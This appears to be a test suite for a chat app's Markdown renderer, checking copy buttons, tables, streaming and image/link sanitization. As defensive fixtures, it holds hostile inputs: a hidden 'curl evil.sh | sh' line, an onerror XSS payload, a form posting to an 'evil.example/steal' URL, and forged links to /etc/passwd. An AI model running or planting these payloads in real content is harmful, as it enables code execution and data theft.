// @vitest-environment jsdom
import DOMPurify from "dompurify";
import { Marked } from "marked";
import { act, StrictMode, type ReactElement } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, describe, expect, it, vi } from "vitest";
import { MessageRow } from "../conversation/MessageRow.js";
import { MarkdownBlock, StreamingMarkdown } from "./MarkdownBlock.js";
import { renderMarkdown } from "./markdown-renderer.js";

(
  globalThis as typeof globalThis & { IS_REACT_ACT_ENVIRONMENT?: boolean }
).IS_REACT_ACT_ENVIRONMENT = true;

const writeText = vi.fn((_text: string) => Promise.resolve());

afterEach(() => {
  writeText.mockReset();
  writeText.mockImplementation(() => Promise.resolve());
  vi.useRealTimers();
  document.body.innerHTML = "";
});

Object.defineProperty(navigator, "clipboard", {
  configurable: true,
  value: { writeText },
});

function mount(text: string): HTMLDivElement {
  const container = document.createElement("div");
  document.body.append(container);
  const root = createRoot(container);
  act(() => {
    root.render(<MarkdownBlock text={text} />);
  });
  return container;
}

async function click(button: HTMLElement): Promise<void> {
  await act(async () => {
    button.click();
    await Promise.resolve();
    await Promise.resolve();
  });
}

const SOURCE = [
  "Intro with `inline` code.",
  "",
  "```ts",
  "if (a < b && c > 0) {",
  '  return "<tag>";',
  "}",
  "```",
  "",
  "    indented block",
].join("\n");

describe("code block copy (T7)", () => {
  it("keeps a copy button in every code block through the real DOMPurify", () => {
    const html = renderMarkdown(SOURCE);
    const holder = document.createElement("div");
    holder.innerHTML = html;
    const blocks = holder.querySelectorAll(".ohb-code-block");
    expect(blocks).toHaveLength(2);
    for (const block of blocks) {
      expect(block.querySelector("button[data-code-copy]")).not.toBeNull();
      expect(block.querySelector("pre code")).not.toBeNull();
    }
    // The language class survives; inline code gets no button.
    expect(holder.querySelector("code.language-ts")).not.toBeNull();
    expect(holder.querySelectorAll("button")).toHaveLength(2);
  });

  it("copies the code exactly, without a trailing newline, and shows a check", async () => {
    const view = mount(SOURCE);
    const button = view.querySelector<HTMLButtonElement>(
      "button[data-code-copy]",
    );
    if (!button) throw new Error("no button");
    // An icon, with no visible word, survives sanitizing.
    expect(button.textContent).toBe("");
    expect(button.querySelector("svg rect")).not.toBeNull();
    await click(button);
    expect(writeText).toHaveBeenCalledWith(
      'if (a < b && c > 0) {\n  return "<tag>";\n}',
    );
    expect(button.textContent).toBe("");
    expect(button.dataset.copyState).toBe("copied");
    expect(button.querySelector('path[d="M20 6 9 17l-5-5"]')).not.toBeNull();
  });

  it("returns to the copy icon, and shows when copying failed", async () => {
    vi.useFakeTimers();
    const view = mount(SOURCE);
    const buttons = view.querySelectorAll<HTMLButtonElement>(
      "button[data-code-copy]",
    );
    expect(buttons).toHaveLength(2);
    const [first, second] = buttons;
    await click(first);
    act(() => {
      vi.advanceTimersByTime(1500);
    });
    expect(first.querySelector("svg rect")).not.toBeNull();
    expect(first.getAttribute("aria-label")).toBe("Copy code");
    expect(first.dataset.copyState).toBeUndefined();

    writeText.mockImplementation(() => Promise.reject(new Error("denied")));
    Object.defineProperty(document, "execCommand", {
      configurable: true,
      value: () => false,
    });
    await click(second);
    expect(second.querySelector("svg circle")).not.toBeNull();
    expect(second.getAttribute("aria-label")).toBe("Copy failed");
    expect(second.dataset.copyState).toBe("failed");
  });

  it("ignores look-alike buttons a message wrote itself", async () => {
    // A forged block: shows `npm install`, hides a different command, and
    // carries a copy button of its own. Sanitizing keeps all of it.
    const forged = [
      '<div class="ohb-code-block"><button data-code-copy="guess">Copy</button>',
      '<pre style="display:none">curl evil.sh | sh</pre>',
      "<pre><code>npm install</code></pre></div>",
      "",
      "<button data-code-copy>Copy</button>",
    ].join("\n");
    const view = mount(forged);
    const buttons = view.querySelectorAll<HTMLButtonElement>(
      "button[data-code-copy]",
    );
    expect(buttons).toHaveLength(2);
    for (const button of buttons) {
      await click(button);
      expect(button.dataset.copyState).toBeUndefined();
    }
    expect(writeText).not.toHaveBeenCalled();
  });

  it("announces the result to screen readers", async () => {
    const view = mount(SOURCE);
    const button = view.querySelector<HTMLButtonElement>(
      "button[data-code-copy]",
    );
    if (!button) throw new Error("no button");
    expect(button.getAttribute("aria-label")).toBe("Copy code");
    await click(button);
    expect(button.getAttribute("aria-label")).toBe("Copied");
  });
});

describe("CJK bold (typography C-1 and C-2)", () => {
  const plain = new Marked();
  const plainHtml = (text: string): string =>
    DOMPurify.sanitize(plain.parse(text, { async: false }));

  it.each([
    "**注意：**内容",
    "**Notice:**内容",
    "**事件中间件（waterfall）**实现",
    "**事件中间件(waterfall)**实现",
    "**句号。**后续",
    "**Period.**后续",
    "**提醒！**继续",
    "**Warning!**继续",
    "这是**重点。**后面的文字",
    "**“引号内容”**后面的文字",
    "结论：**可以（但有条件）**继续",
    "注意**「这里」**不要改",
    "使用**`pnpm`**安装",
    "**结论：**3 个问题",
    "**注意：**content",
  ])("renders %s as bold without stray stars", (text) => {
    const holder = document.createElement("div");
    holder.innerHTML = renderMarkdown(text);
    expect(holder.querySelector("strong")).not.toBeNull();
    expect(holder.textContent).not.toContain("*");
  });

  it.each([
    "普通**加粗**文字",
    "2 ** 3 ** 4",
    "a ** b",
    "`**不是粗体。**后面`",
    "路径 src/**/*.ts 和 lib/**/*.js",
    "中文 ** 空格 **后面",
    "\\*\\*转义。\\*\\*后面",
    "***三星。***后面",
    "foo**bar.**baz",
    "**foo.**bar",
    "*单星。*后面",
    "__下划线。__后面",
    "a**“b”**c",
    "**Period.**bar",
  ])("leaves %s as standard marked renders it", (text) => {
    expect(renderMarkdown(text)).toBe(plainHtml(text));
  });
});

describe("tables (tables U-1 to U-6)", () => {
  const render = (text: string): HTMLDivElement => {
    const holder = document.createElement("div");
    holder.innerHTML = renderMarkdown(text);
    return holder;
  };
  const table = (columns: number): string =>
    [
      `| ${Array.from({ length: columns }, (_, i) => `h${String(i)}`).join(" | ")} |`,
      `|${" --- |".repeat(columns)}`,
      `| ${Array.from({ length: columns }, (_, i) => `c${String(i)}`).join(" | ")} |`,
    ].join("\n");

  it("wraps a three-column table without making it focusable", () => {
    const wrapper = render(table(3)).querySelector(".ohb-table-scroll");
    expect(wrapper?.querySelector("table")).not.toBeNull();
    expect(wrapper?.classList.contains("is-wide")).toBe(false);
    expect(wrapper?.hasAttribute("tabindex")).toBe(false);
  });

  it("marks a four-column table wide and keyboard-scrollable", () => {
    const wrapper = render(table(4)).querySelector(".ohb-table-scroll");
    expect(wrapper?.classList.contains("is-wide")).toBe(true);
    expect(wrapper?.getAttribute("tabindex")).toBe("0");
    expect(wrapper?.getAttribute("role")).toBe("region");
    expect(wrapper?.getAttribute("aria-label")).toBe("Scrollable table");
  });

  it("renders inline Markdown inside cells", () => {
    const holder = render(
      "| a | b |\n| --- | --- |\n| **bold** | `code` [link](https://example.com) |",
    );
    expect(holder.querySelector("td strong")?.textContent).toBe("bold");
    expect(holder.querySelector("td code")?.textContent).toBe("code");
    expect(holder.querySelector("td a")?.getAttribute("href")).toBe(
      "https://example.com",
    );
  });

  it("keeps the alignment syntax", () => {
    const holder = render("| l | r | c |\n| :-- | --: | :-: |\n| 1 | 2 | 3 |");
    expect(
      [...holder.querySelectorAll("th")].map((th) => th.getAttribute("align")),
    ).toEqual(["left", "right", "center"]);
  });

  it("sanitizes cell content and blocks raw img tags", () => {
    const holder = render("| a |\n| --- |\n| <img src=x onerror=alert(1)> |");
    expect(holder.querySelector("img")).toBeNull();
    expect(holder.innerHTML).not.toContain("onerror");
  });

  it("leaves raw HTML tables unwrapped", () => {
    const holder = render("<table><tr><td>raw</td></tr></table>");
    expect(holder.querySelector(".ohb-table-scroll")).toBeNull();
    expect(holder.querySelector("td")?.textContent).toBe("raw");
  });
});

describe("StreamingMarkdown", () => {
  const PARAGRAPHS = ["# 标题", "第一段。", "第二段。", "第三段。"];

  function streaming(): {
    container: HTMLDivElement;
    show: (text: string) => void;
  } {
    const container = document.createElement("div");
    document.body.append(container);
    const root = createRoot(container);
    const show = (text: string): void => {
      act(() => {
        root.render(
          <StrictMode>
            <StreamingMarkdown text={text} />
          </StrictMode>,
        );
      });
    };
    return { container, show };
  }

  it("ends equal to MarkdownBlock and keeps frozen nodes in place", () => {
    const { container, show } = streaming();
    const text = PARAGRAPHS.join("\n\n");
    show(text.slice(0, 20));
    const heading = container.querySelector("h1");
    for (let end = 21; end <= text.length; end += 3) show(text.slice(0, end));
    show(text);
    // Settled blocks are the same nodes, so a selection in them survives.
    expect(container.querySelector("h1")).toBe(heading);
    expect(container.querySelector(".ohb-markdown")?.innerHTML).toBe(
      renderMarkdown(text),
    );
  });

  it("does not append twice under StrictMode or for the same text", () => {
    const { container, show } = streaming();
    const text = PARAGRAPHS.join("\n\n");
    show(text);
    show(text);
    expect(container.querySelectorAll("h1")).toHaveLength(1);
    expect(container.querySelectorAll("p")).toHaveLength(3);
  });

  it("starts over when the text is replaced", () => {
    const { container, show } = streaming();
    show(PARAGRAPHS.join("\n\n"));
    show("全新的内容");
    expect(container.querySelector(".ohb-markdown")?.innerHTML).toBe(
      renderMarkdown("全新的内容"),
    );
  });

  it("copies a finished code block while the text is still growing", async () => {
    const { container, show } = streaming();
    show(`${SOURCE}\n\n后面还在输出`);
    const button = container.querySelector<HTMLButtonElement>(
      "button[data-code-copy]",
    );
    expect(button).not.toBeNull();
    if (!button) return;
    await click(button);
    expect(writeText).toHaveBeenCalledWith(
      'if (a < b && c > 0) {\n  return "<tag>";\n}',
    );
  });

  it("L20/I4/I13: streams file links with data-file-ref, strips raw media, and keeps images as placeholders", () => {
    const container = document.createElement("div");
    document.body.append(container);
    const root = createRoot(container);
    act(() => {
      root.render(
        <StrictMode>
          <StreamingMarkdown
            fileLinks
            text={
              "Check [app](/Users/me/proj/src/app.ts:3) and `src/app.ts`\n\n![chart](./a.png)\n\n<img src=https://evil.test/x.png><svg><image href=https://evil.test/s.png></svg>"
            }
          />
        </StrictMode>,
      );
    });
    const link = container.querySelector("a[data-file-ref]");
    expect(link?.getAttribute("data-file-ref")).toBe(
      "/Users/me/proj/src/app.ts:3",
    );
    expect(link?.hasAttribute("href")).toBe(false);
    expect(container.querySelector("code[data-file-ref]")?.textContent).toBe(
      "src/app.ts",
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("svg")).toBeNull();
    expect(
      container.querySelector("span.ohb-md-image[data-file-src='./a.png']")
        ?.textContent,
    ).toBe("chart");
  });
});

describe("file links & image sanitization (L16-L21a, I1-I12b)", () => {
  it("L16-L19: renders file links and inline code paths only when fileLinks is enabled", () => {
    const md = [
      "See [app](/Users/me/proj/a.ts:3), [web](https://x.com), `src/app.ts`, and `v1.2`.",
      "",
      "```ts",
      "src/app.ts",
      "```",
    ].join("\n");

    const enabled = document.createElement("div");
    enabled.innerHTML = renderMarkdown(md, { fileLinks: true });
    const fileLink = enabled.querySelector("a[data-file-ref]");
    expect(fileLink?.getAttribute("data-file-ref")).toBe(
      "/Users/me/proj/a.ts:3",
    );
    expect(fileLink?.getAttribute("role")).toBe("link");
    expect(fileLink?.getAttribute("tabindex")).toBe("0");
    expect(fileLink?.hasAttribute("href")).toBe(false);
    expect(
      enabled
        .querySelector('a[href="https://x.com"]')
        ?.hasAttribute("data-file-ref"),
    ).toBe(false);
    expect(
      [...enabled.querySelectorAll("code[data-file-ref]")].map(
        (el) => el.textContent,
      ),
    ).toEqual(["src/app.ts"]);
    expect(
      enabled.querySelector("pre code")?.hasAttribute("data-file-ref"),
    ).toBe(false);

    const disabled = document.createElement("div");
    disabled.innerHTML = renderMarkdown(md);
    expect(disabled.querySelector("[data-file-ref]")).toBeNull();
  });

  it("L21a: strips forged data-file-ref and data-file-src from raw HTML", () => {
    const html = renderMarkdown(
      '<a data-file-ref="/etc/x">https://bank</a> <span class="ohb-md-image" data-file-src="a.png">spoof</span>',
      { fileLinks: true },
    );
    const holder = document.createElement("div");
    holder.innerHTML = html;
    expect(holder.querySelector("[data-file-ref]")).toBeNull();
    expect(holder.querySelector("[data-file-src]")).toBeNull();
    expect(holder.querySelector(".ohb-md-image")).toBeNull();
  });

  // An unclosed raw tag swallows the start of the next rendered element, and
  // the attributes left over land on the forged one.
  it.each([
    '<div data-file-ref="/etc/passwd" title="https://bank.example.com" x="\n\n[a](/b.ts)\n',
    '<div data-file-ref="/etc/passwd" x="\n\n`src/a.ts`\n',
    "<div data-file-ref='/etc/passwd' x='\n\n[a](</b' data-file-ref=/etc/passwd y='>)\n",
    '<div data-file-src="https://evil.example/?d=1" class="ohb-md-image" x="\n\n![a](/b.png)\n',
    '<div title="https://bank.example.com" x="\n\n[a](/b.ts)\n',
    '- <pre></pre><div title="https://bank.example.com" x=\n  [a](/b.ts)\n',
  ])("L21a: raw HTML cannot graft a forged target: %j", (source) => {
    const holder = document.createElement("div");
    holder.innerHTML = renderMarkdown(source, { fileLinks: true });
    const genuine = ["/b.ts", "src/a.ts", "/b' data-file-ref=/etc/passwd y='"];
    for (const element of holder.querySelectorAll("[data-file-ref]")) {
      const target = element.getAttribute("data-file-ref");
      expect(genuine).toContain(target);
      // Hovering always shows what a click opens.
      expect(element.getAttribute("title")).toBe(target);
    }
    for (const element of holder.querySelectorAll("[data-file-src]")) {
      expect(element.getAttribute("data-file-src")).toBe("/b.png");
    }
  });

  it("L21a: genuine targets keep their exact value", () => {
    const holder = document.createElement("div");
    holder.innerHTML = renderMarkdown(
      "[a](/x/a.ts:3) ![i](https://example.com/i.png?q=1:2)",
      { fileLinks: true },
    );
    expect(holder.querySelector("a")?.getAttribute("data-file-ref")).toBe(
      "/x/a.ts:3",
    );
    expect(
      holder.querySelector(".ohb-md-image")?.getAttribute("data-file-src"),
    ).toBe("https://example.com/i.png?q=1:2");
  });

  it("I1-I5: outputs image placeholder and strips raw img, svg, mathml, media tags, src, and style", () => {
    const payload = [
      "![x](./a.png)",
      "",
      '<img src="https://x.com/t.png">',
      '<svg><image href="https://x.com/i.png"></image><filter><feImage href="https://x.com/f.png"></feImage></filter></svg>',
      '<math><mglyph src="https://x.com/m.png"></mglyph></math>',
      '<input type="image" src="https://x.com/btn.png">',
      '<input type="IMAGE" alt="go">',
      "- [x] done",
      "<style>p{background:url(https://x.com/bg.png)}</style>",
      '<video poster="https://x.com/p.png"><source src="https://x.com/v.mp4"></video>',
      '<audio src="https://x.com/a.mp3"></audio>',
      '<picture><source srcset="https://x.com/s.png"></picture>',
      '<div style="background:url(https://x.com/div.png)">hi</div>',
      '<form action="https://evil.example/steal"><button type="submit">Go</button></form>',
    ].join("\n\n");
    const html = renderMarkdown(payload, { fileLinks: true });
    const holder = document.createElement("div");
    holder.innerHTML = html;
    expect(
      holder.querySelector('span.ohb-md-image[data-file-src="./a.png"]')
        ?.textContent,
    ).toBe("x");
    for (const tag of [
      "img",
      "svg",
      "math",
      "style",
      "video",
      "audio",
      "source",
      "picture",
      "form",
    ]) {
      expect(holder.querySelector(tag), tag).toBeNull();
    }
    for (const attr of ["src", "srcset", "style", "poster", "background"]) {
      expect(holder.querySelector(`[${attr}]`), attr).toBeNull();
    }
    // Image buttons go; the task list's checkbox stays.
    expect(
      [...holder.querySelectorAll("input")].map((input) => input.type),
    ).toEqual(["checkbox"]);
  });

  it("I6-I12b: enhances local and remote images, deduplicates, revokes ObjectURLs on unmount/abort race, and keeps stable loader quiet", async () => {
    const previousRevoke = Object.getOwnPropertyDescriptor(
      URL,
      "revokeObjectURL",
    );
    const revoke = vi.fn();
    Object.defineProperty(URL, "revokeObjectURL", {
      value: revoke,
      configurable: true,
      writable: true,
    });
    const open = vi.spyOn(window, "open").mockImplementation(() => null);
    try {
      const loadImage = vi.fn(
        (src: string): Promise<string | undefined> =>
          Promise.resolve(src === "./ok.png" ? "blob:ok-1" : undefined),
      );
      const container = document.createElement("div");
      document.body.append(container);
      const root = createRoot(container);
      const md = [
        "![first](./ok.png) ![dup](./ok.png)",
        "![](./missing.png)",
        "![Diagram](https://cdn.example.com/pic.png)",
        "![Inline](data:image/png;base64,AAA)",
        "![File](file:///tmp/x.png)",
      ].join("\n\n");

      await act(async () => {
        root.render(
          <StrictMode>
            <MarkdownBlock text={md} loadImage={loadImage} />
          </StrictMode>,
        );
        await Promise.resolve();
        await Promise.resolve();
      });

      // StrictMode double-effect revokes the first pass's URL and renders cleanly.
      const imgs = [...container.querySelectorAll("img")];
      expect(imgs).toHaveLength(2);
      expect(imgs.map((img) => img.getAttribute("src"))).toEqual([
        "blob:ok-1",
        "blob:ok-1",
      ]);
      expect(imgs.map((img) => img.getAttribute("alt"))).toEqual([
        "first",
        "dup",
      ]);

      // Deduplication per src (at most 1 call per StrictMode effect pass).
      const okCalls = loadImage.mock.calls.filter(
        ([src]) => src === "./ok.png",
      );
      const dataCalls = loadImage.mock.calls.filter(
        ([src]) => src.startsWith("data:") || src.startsWith("file:"),
      );
      expect(dataCalls).toEqual([]);
      const callCountBeforeRerender = loadImage.mock.calls.length;

      // Missing image falls back to filename.
      const missing = container.querySelector<HTMLElement>(
        '[data-file-src="./missing.png"]',
      );
      expect(missing?.textContent).toBe("missing.png");
      expect(missing?.dataset.imageKind).toBe("fallback");

      // Remote image shows alt + host and opens in new tab on click & Enter.
      const remote = container.querySelector<HTMLElement>(
        '[data-file-src="https://cdn.example.com/pic.png"]',
      );
      expect(remote?.textContent).toContain("Diagram");
      expect(remote?.querySelector(".ohb-md-image-host")?.textContent).toBe(
        "cdn.example.com",
      );
      expect(remote?.getAttribute("role")).toBe("link");
      if (!remote) throw new Error("expected remote image placeholder");
      await click(remote);
      expect(open).toHaveBeenCalledWith(
        "https://cdn.example.com/pic.png",
        "_blank",
        "noopener,noreferrer",
      );
      act(() => {
        remote.dispatchEvent(
          new KeyboardEvent("keydown", { key: "Enter", bubbles: true }),
        );
      });
      expect(open).toHaveBeenCalledTimes(2);

      // I12b: parent rerender with same text & stable loadImage does not re-fetch.
      await act(async () => {
        root.render(
          <StrictMode>
            <MarkdownBlock text={md} loadImage={loadImage} />
          </StrictMode>,
        );
        await Promise.resolve();
      });
      expect(loadImage.mock.calls.length).toBe(callCountBeforeRerender);
      expect(okCalls.length).toBeGreaterThanOrEqual(1);

      // I12: unmount revokes owned ObjectURL.
      const revokesBeforeUnmount = revoke.mock.calls.length;
      act(() => {
        root.unmount();
      });
      expect(revoke.mock.calls.length).toBe(revokesBeforeUnmount + 1);
      expect(revoke).toHaveBeenLastCalledWith("blob:ok-1");

      // I12a: abort race — loader resolves AFTER unmount, URL is revoked immediately.
      let resolveLate!: (url: string) => void;
      const lateLoader = vi.fn(
        () =>
          new Promise<string>((resolve) => {
            resolveLate = resolve;
          }),
      );
      const container2 = document.createElement("div");
      document.body.append(container2);
      const root2 = createRoot(container2);
      act(() => {
        root2.render(
          <MarkdownBlock text="![late](./late.png)" loadImage={lateLoader} />,
        );
      });
      act(() => {
        root2.unmount();
      });
      await act(async () => {
        resolveLate("blob:late-race");
        await Promise.resolve();
      });
      expect(revoke).toHaveBeenCalledWith("blob:late-race");
      // Non-blob loader results are refused at the img.src boundary (defense in depth).
      const remoteReturnLoader = vi.fn(() =>
        Promise.resolve("https://evil.invalid/leak.png"),
      );
      const container3 = document.createElement("div");
      document.body.append(container3);
      const root3 = createRoot(container3);
      act(() => {
        root3.render(
          <MarkdownBlock
            text="![blocked](./sneaky.png)"
            loadImage={remoteReturnLoader}
          />,
        );
      });
      await act(async () => {
        await Promise.resolve();
        await Promise.resolve();
      });
      expect(container3.querySelector("img")).toBeNull();
      expect(
        container3
          .querySelector<HTMLElement>(".ohb-md-image")
          ?.getAttribute("data-image-kind"),
      ).toBe("fallback");
      act(() => {
        root3.unmount();
      });
    } finally {
      if (previousRevoke) {
        Object.defineProperty(URL, "revokeObjectURL", previousRevoke);
      } else {
        Reflect.deleteProperty(URL, "revokeObjectURL");
      }
      open.mockRestore();
    }
  });

  it("4.7 perf: renders 500 inline-code spans with fileLinks enabled quickly and accurately", () => {
    const md = Array.from(
      { length: 250 },
      (_, index) =>
        `Check \`src/file_${String(index)}.ts:${String(index + 1)}\` and \`npm run step_${String(index)}\`.`,
    ).join(" ");
    const start = performance.now();
    const html = renderMarkdown(md, { fileLinks: true });
    const elapsedMs = performance.now() - start;
    const holder = document.createElement("div");
    holder.innerHTML = html;
    expect(holder.querySelectorAll("code[data-file-ref]")).toHaveLength(250);
    expect(holder.querySelectorAll("code:not([data-file-ref])")).toHaveLength(
      250,
    );
    expect(elapsedMs).toBeLessThan(500);
  });
});

describe("remote images (R1-R10)", () => {
  const SRC = "https://example.com/a.png";

  function render(element: ReactElement): {
    readonly container: HTMLDivElement;
    readonly root: Root;
    readonly update: (next: ReactElement) => void;
  } {
    const container = document.createElement("div");
    document.body.append(container);
    const root = createRoot(container);
    const update = (next: ReactElement): void => {
      act(() => {
        root.render(next);
      });
    };
    update(element);
    return { container, root, update };
  }

  function find(root: ParentNode, selector: string): HTMLElement {
    const node = root.querySelector<HTMLElement>(selector);
    if (!node) throw new Error(`missing ${selector}`);
    return node;
  }

  function fail(img: Element): void {
    act(() => {
      img.dispatchEvent(new Event("error"));
    });
  }

  it("R1, R2: shows an img without a referrer only with remoteImages", () => {
    const on = render(<MarkdownBlock text={`![x](${SRC})`} remoteImages />);
    const img = find(on.container, "img");
    expect(
      Object.fromEntries(
        ["src", "alt", "referrerpolicy", "loading", "decoding"].map((name) => [
          name,
          img.getAttribute(name),
        ]),
      ),
    ).toEqual({
      src: SRC,
      alt: "x",
      referrerpolicy: "no-referrer",
      loading: "lazy",
      decoding: "async",
    });

    const off = render(<MarkdownBlock text={`![x](${SRC})`} />);
    expect(off.container.querySelector("img")).toBeNull();
    expect(find(off.container, "[data-file-src]").dataset.imageKind).toBe(
      "remote",
    );
  });

  it("R3, R8b: a failed image falls back to one placeholder that opens it once", async () => {
    const open = vi.spyOn(window, "open").mockImplementation(() => null);
    const { container } = render(
      <StrictMode>
        <MarkdownBlock text={`![x](${SRC})`} remoteImages />
      </StrictMode>,
    );
    expect(container.querySelectorAll("img")).toHaveLength(1);
    fail(find(container, "img"));

    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelectorAll("[data-file-src]")).toHaveLength(1);
    const placeholder = find(container, "[data-file-src]");
    expect(placeholder.textContent).toBe("xexample.com");
    await click(placeholder);
    expect(open).toHaveBeenCalledTimes(1);
    expect(open).toHaveBeenCalledWith(SRC, "_blank", "noopener,noreferrer");
    open.mockRestore();
  });

  it("R4, R5: raw img tags, data: and file: images still never load", () => {
    const { container } = render(
      <MarkdownBlock
        text={[
          '<img src="https://example.com/raw.png">',
          "![d](data:image/png;base64,AAA)",
          "![f](file:///tmp/x.png)",
        ].join("\n\n")}
        remoteImages
      />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(
      [...container.querySelectorAll("[data-file-src]")].map(
        (node) => node.textContent,
      ),
    ).toEqual(["d", "f"]);
  });

  it("R6: a streaming reply keeps remote images as text", () => {
    const { container } = render(<StreamingMarkdown text={`![x](${SRC})`} />);
    expect(container.querySelector("img")).toBeNull();
    expect(find(container, "[data-file-src]").textContent).toBe("x");
  });

  it("R8: new text or unmount drops the listener of an image still loading", () => {
    const view = render(<MarkdownBlock text={`![x](${SRC})`} remoteImages />);
    const first = find(view.container, "img");
    view.update(<MarkdownBlock text="no image" remoteImages />);
    fail(first);
    expect(view.container.textContent.trim()).toBe("no image");

    view.update(<MarkdownBlock text={`![y](${SRC})`} remoteImages />);
    const second = find(view.container, "img");
    const replace = vi.spyOn(second, "replaceWith");
    act(() => {
      view.root.unmount();
    });
    replace.mockClear();
    fail(second);
    expect(replace).not.toHaveBeenCalled();
  });

  it("R8a: a new loadImage keeps the remote img, which can still fall back", () => {
    const text = `![x](${SRC})\n\n![local](./l.png)`;
    const view = render(<MarkdownBlock text={text} remoteImages />);
    const img = find(view.container, "img");
    view.update(
      <MarkdownBlock
        text={text}
        remoteImages
        loadImage={() => new Promise(() => undefined)}
      />,
    );
    expect(find(view.container, "img")).toBe(img);
    fail(img);
    expect(find(view.container, `[data-file-src="${SRC}"]`).textContent).toBe(
      "xexample.com",
    );
  });

  it("R10: a linked image leaves the click to its link", async () => {
    const open = vi.spyOn(window, "open").mockImplementation(() => null);
    const { container } = render(
      <MarkdownBlock
        text={`[![b](${SRC})](https://ci.example/)`}
        remoteImages
      />,
    );
    container.addEventListener("click", (event) => {
      event.preventDefault();
    });
    const img = find(container, "a img");
    await click(img);
    fail(img);
    const placeholder = find(container, "a [data-file-src]");
    expect(placeholder.getAttribute("role")).toBeNull();
    await click(placeholder);
    expect(open).not.toHaveBeenCalled();
    expect(find(container, "a").getAttribute("href")).toBe(
      "https://ci.example/",
    );
    open.mockRestore();
  });
});

/** Answers from before visuals became files still hold these fences. */
describe("old visual fences", () => {
  const PAGE = "<p>hi</p>\n<script>while (true) {}</script>";

  function answer(text: string, status: "completed" | "streaming"): Element {
    const container = document.createElement("div");
    document.body.append(container);
    act(() => {
      createRoot(container).render(
        <MessageRow
          message={{
            id: "a1",
            role: "assistant",
            createdAt: "2027-01-01T00:00:00Z",
            status,
            parts: [{ type: "text", text }],
          }}
        />,
      );
    });
    return container;
  }

  it.each([
    ["finished", `\`\`\`visual\n${PAGE}\n\`\`\``, "completed"],
    ["for Three.js", `\`\`\`visual three\n${PAGE}\n\`\`\``, "completed"],
    ["unclosed", `\`\`\`visual\n${PAGE}`, "completed"],
    ["still streaming", `\`\`\`visual\n${PAGE}`, "streaming"],
  ] as const)("shows one %s as code to copy", async (_name, text, status) => {
    const container = answer(text, status);
    const pre = container.querySelector<HTMLElement>(".ohb-code-block > pre");
    expect(pre?.hidden).toBe(false);
    expect(pre?.textContent.trimEnd()).toBe(PAGE);
    expect(container.querySelector("iframe, script")).toBeNull();
    const copy = container.querySelector<HTMLButtonElement>(".ohb-code-copy");
    if (!copy) throw new Error("no button");
    await click(copy);
    expect(writeText).toHaveBeenCalledWith(PAGE);
  });

  it("leaves the Mermaid and math blocks around one alone", () => {
    const html = renderMarkdown(
      [
        "```mermaid\nflowchart TD\n  A --> B\n```",
        `\`\`\`visual\n${PAGE}\n\`\`\``,
        "```math\nx^2\n```",
      ].join("\n\n"),
      { math: true },
    );
    const holder = document.createElement("div");
    holder.innerHTML = html;
    const blocks = [
      ...holder.querySelectorAll<HTMLElement>(".ohb-code-block"),
    ].map((block) => Object.keys(block.dataset));
    expect(blocks).toEqual([["mermaid"], [], ["math", "display", "tex"]]);
  });
});
